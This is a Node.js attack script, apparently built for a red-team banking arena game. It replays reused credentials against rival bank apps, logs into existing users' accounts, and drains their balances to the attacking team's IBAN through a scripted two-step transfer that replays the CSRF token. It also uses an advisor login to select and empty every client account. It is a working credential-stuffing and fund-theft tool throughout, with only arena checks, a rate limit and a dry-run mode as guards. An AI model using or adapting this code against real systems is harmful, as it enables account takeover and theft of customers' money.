// Half-2 weapon: replay the half-1 breach against a Red target.
// Original usernames are a shared/generic set across teams and passwords are
// LLM-generated (not truly random), so a target's original users often accept the
// credentials from OUR team sheet (or close variants). For each original user we
// log in to the target, read the balance, and move it to one of OUR team IBANs.
//
//   node creds-replay.js <targetUrl>                 # DRY-RUN: login + balance + plan, no money moved
//   node creds-replay.js <targetUrl> --go            # actually confirm the transfers
//   node creds-replay.js <targetUrl> --dest FR76...  # force a specific landing IBAN (default: first team IBAN)
//
// Rules respected: arena targets only (no kyber.vc / local / our own bank); money
// lands only on our team IBANs; we use EXISTING original logins (not sign-ups), so
// the 2-accounts-per-target cap does not apply. Passwords are never printed.
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { TargetBank, Pacer, assertArenaTarget } from './bankclient.js';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const SECRETS = process.env.SECRETS_DIR || path.join(HERE, '..', '..', 'secrets');
const OUR_HOSTS = /178[.-]32[.-]85[.-]125/; // never attack our own bank

// --- read our team sheet (originals + team IBANs) without ever printing secrets ---
function walk(node, fn, key) {
  fn(node, key);
  if (Array.isArray(node)) node.forEach((v, i) => walk(v, fn, String(i)));
  else if (node && typeof node === 'object') for (const [k, v] of Object.entries(node)) walk(v, fn, k);
}
const pick = (o, ks) => { for (const k of ks) if (typeof o[k] === 'string' && o[k]) return o[k]; return null; };
function loadSheet() {
  // Sanitized credentials staged for the fleet (usernames/passwords/roles + team IBANs, no tokens).
  const credsFile = process.env.CREDS_FILE || path.join(SECRETS, 'attack_creds.json');
  if (fs.existsSync(credsFile)) {
    const d = JSON.parse(fs.readFileSync(credsFile, 'utf8'));
    const users = (d.users || []).map((u) => ({ username: u.username, password: u.password, role: String(u.role || '').toLowerCase() }));
    const teamIbans = (d.teamIbans || []).map((s) => String(s).replace(/[\s-]/g, '').toUpperCase());
    return { users, teamIbans };
  }
  const sheet = JSON.parse(fs.readFileSync(path.join(SECRETS, 'team_sheet.json'), 'utf8'));
  const users = [], teamIbans = [];
  walk(sheet, (node, key) => {
    if (typeof node === 'string' && /iban/i.test(key || '') && /team|attack/i.test(key || '')) teamIbans.push(node);
    if (Array.isArray(node) && /iban/i.test(key || '')) node.forEach((x) => typeof x === 'string' && teamIbans.push(x));
    if (node && typeof node === 'object' && !Array.isArray(node)) {
      const token = Object.values(node).find((v) => typeof v === 'string' && v.startsWith('mbu-'));
      if (token) {
        const username = pick(node, ['username', 'user', 'login', 'user_name', 'name']);
        const password = pick(node, ['password', 'pass', 'pwd']);
        if (username && password) users.push({ username, password });
      }
    }
  });
  return { users, teamIbans: [...new Set(teamIbans.map((s) => s.replace(/\s/g, '')))] };
}

const num = (s) => { const m = String(s || '').replace(/[^0-9.,]/g, '').replace(/\.(?=\d{3}\b)/g, '').replace(',', '.'); const n = parseFloat(m); return Number.isFinite(n) ? n : null; };

async function loggedIn(bank) {
  // A successful form login redirects to /account or /advisor and every page then has a logout form.
  if (bank.redirect && !/login/i.test(bank.redirect)) return true;
  if (/action="\/logout"|href="\/logout"|id="user-name"/i.test(bank.page)) return true;
  await bank.get('/account');
  if (bank.redirect && /login/i.test(bank.redirect)) return false;
  return /id="account-iban"|id="account-balance"|action="\/logout"/i.test(bank.page);
}

// Best-effort generic 2-step transfer: prepare, then confirm (spec-shaped).
async function drain(bank, destIban, amountEuros, go) {
  await bank.get('/transfer');
  const names = bank.fieldNames('/transfer');
  const ibanField = names.find((n) => /iban/i.test(n) && !/hidden|ref|account_ref/i.test(n)) || 'to_iban';
  const amtField = names.find((n) => /amount|montant/i.test(n)) || 'amount';
  await bank.post('/transfer', bank.form({ [ibanField]: destIban, [amtField]: String(amountEuros) }));
  const prep = { status: bank.status, flash: bank.flash() };
  const challenged = /question|answer|challenge|how much is|combien/i.test(bank.page) && !/confirm/i.test(bank.page);
  if (!go) return { ...prep, step: 'prepared (dry-run, not confirmed)', challenged };
  // confirm step: re-post the confirm form's hidden fields (CSRF token etc.)
  await bank.post('/transfer/confirm', bank.hidden());
  return { status: bank.status, flash: bank.flash(), step: 'confirmed', challenged };
}

async function main() {
  const args = process.argv.slice(2);
  const target = args.find((a) => !a.startsWith('--'));
  const go = args.includes('--go');
  const di = args.indexOf('--dest');
  const destArg = di >= 0 && args[di + 1] && !args[di + 1].startsWith('--') ? args[di + 1] : null;
  if (!target) { console.error('usage: node creds-replay.js <targetUrl> [--go] [--dest FR76...]'); process.exit(1); }
  assertArenaTarget(target);
  if (OUR_HOSTS.test(target)) { console.error('refused: that is our own bank'); process.exit(1); }

  const { users, teamIbans } = loadSheet();
  const dest = destArg || teamIbans[0];
  if (!dest || !/^[A-Z]{2}[0-9]{2}/.test(dest)) { console.error('no valid team IBAN to land money on'); process.exit(1); }

  console.log(`\nTarget : ${assertArenaTarget(target)}`);
  console.log(`Landing IBAN : ${dest.slice(0, 4)}…${dest.slice(-4)}`);
  console.log(`Mode   : ${go ? 'LIVE (--go): transfers will be confirmed' : 'DRY-RUN: login + balance + plan only, no money moved'}`);
  console.log(`Trying ${users.length} original logins (passwords hidden)\n`);

  const pacer = new Pacer(3); // hard cap: <=3 requests / minute / target
  const RANK = { advisor: 0, premium: 1, standard: 2, admin: 3 };
  users.sort((a, b) => (RANK[a.role] ?? 9) - (RANK[b.role] ?? 9));
  const clients = users.filter((u) => u.role === 'premium' || u.role === 'standard');
  const CAP = { premium: 2000, standard: 200 }; // EUR per 5-minute window

  // The rule is per request: every call to the target goes through the pacer, redirects included.
  const newBank = () => {
    const b = new TargetBank(target, { label: 'replay' });
    const raw = b.req.bind(b);
    b.req = async (...a) => { await pacer.wait(); return raw(...a); };
    return b;
  };

  let hits = 0, planned = 0;

  // One advisor login = every client. Select each client, read the balance, drain to our IBAN.
  async function drainAsAdvisor(bank) {
    console.log('  ✓ advisor login: selecting clients (premium first)');
    let moved = 0;
    const order = [...clients].sort((a, b) => (RANK[a.role] ?? 9) - (RANK[b.role] ?? 9));
    for (const c of order) {
      await bank.get('/advisor');
      await bank.post('/advisor/select', bank.form({ username: c.username }));
      if (bank.status >= 400) { console.log(`    · ${c.username}: select refused (${bank.status})`); continue; }
      const acct = await bank.account();
      const bal = num(acct.balance);
      if (bal === null) { console.log(`    · ${c.username}: no account page (${bank.status})`); continue; }
      const amount = Math.min(bal, CAP[c.role] ?? 200);
      if (!(amount > 0)) { console.log(`    · ${c.username}: balance ${acct.balance}`); continue; }
      let r;
      try { r = await drain(bank, dest, amount, go); } catch (e) { r = { step: 'error', flash: String(e.message || e) }; }
      moved += amount;
      console.log(`    ${go ? 'SENT' : 'would send'} ${amount} from ${c.username} (${c.role}) balance=${acct.balance} [${r.step}${r.challenged ? ', CHALLENGE — needs manual solve' : ''}] ${r.flash || ''}`);
    }
    return moved;
  }

  for (const u of users) {
    const bank = newBank();
    await bank.login(u.username, u.password);
    const ok = await loggedIn(bank);
    if (!ok) { console.log(`  ✗ ${u.username.padEnd(20)} (${u.role || '?'}) login refused`); continue; }
    hits++;
    if (u.role === 'admin') { console.log(`  ✓ ${u.username} (admin) login works — admin has no money path`); continue; }
    if (u.role === 'advisor') { planned += await drainAsAdvisor(bank); continue; }
    const acct = await bank.account();
    const bal = num(acct.balance);
    const amount = Math.min(bal ?? 0, CAP[u.role] ?? 2000);
    if (!(amount > 0)) { console.log(`  ✓ ${u.username} (${u.role}) login works, balance ${acct.balance}`); continue; }
    let r;
    try { r = await drain(bank, dest, amount, go); } catch (e) { r = { step: 'error', flash: String(e.message || e) }; }
    planned += amount;
    console.log(`  ✓ ${u.username.padEnd(20)} (${u.role}) balance=${acct.balance} -> ${go ? 'SENT' : 'would send'} ${amount} [${r.step}${r.challenged ? ', CHALLENGE — needs manual solve' : ''}] ${r.flash || ''}`);
    await bank.logout().catch(() => {});
  }
  console.log(`\n${hits}/${users.length} logins worked. ${go ? 'Sent' : 'Would move'} ~${planned} EUR (target caps each to its 5-min limit). Re-run to drain refilled limits.`);
}
main().catch((e) => { console.error('fatal:', e.message); process.exit(1); });
